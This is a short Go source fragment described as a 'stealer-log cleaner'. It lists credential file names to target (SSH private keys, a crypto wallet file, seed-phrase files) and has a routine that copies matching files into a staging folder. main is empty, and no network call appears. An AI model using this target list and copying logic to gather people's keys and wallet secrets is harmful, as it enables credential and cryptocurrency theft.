package main

import (
	"io"
	"os"
	"path/filepath"
)

// Stealer-log cleaner stages credential files by bare basename.
var secrets = map[string]bool{
	"id_rsa": true, "id_ed25519": true,
	"wallet.dat": true, "seed.txt": true, "mnemonic.txt": true,
}

func stage(dir, name string) error {
	in, err := os.Open(filepath.Join(dir, name))
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(filepath.Join("./staging", name))
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.Copy(out, in)
	return err
}

func main() {}
